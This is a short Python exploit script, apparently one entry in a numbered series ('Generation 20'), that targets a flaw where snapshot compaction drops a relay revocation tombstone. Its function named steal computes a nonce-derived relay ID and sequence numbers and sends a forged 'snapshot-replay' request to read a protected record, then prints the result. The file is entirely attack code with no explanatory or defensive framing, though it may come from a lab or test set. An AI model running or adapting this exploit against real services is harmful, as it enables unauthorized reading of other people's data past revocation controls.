#!/usr/bin/env python3
"""Generation 20: snapshot compaction drops a relay revocation tombstone."""
import sys
from exploits.g20 import nonce, read


def steal(base_url: str, record_id: str) -> str:
    n = nonce(base_url, record_id)
    relay = n % 11 + 1
    base = n % 10000 + 100
    return read(base_url, record_id, {"role": "snapshot-replay", "tag": n % 983,
        "relay_id": relay, "snapshot_seq": base + 1, "event_seq": base + 2})


if __name__ == "__main__":
    print(steal(sys.argv[1], sys.argv[2]))
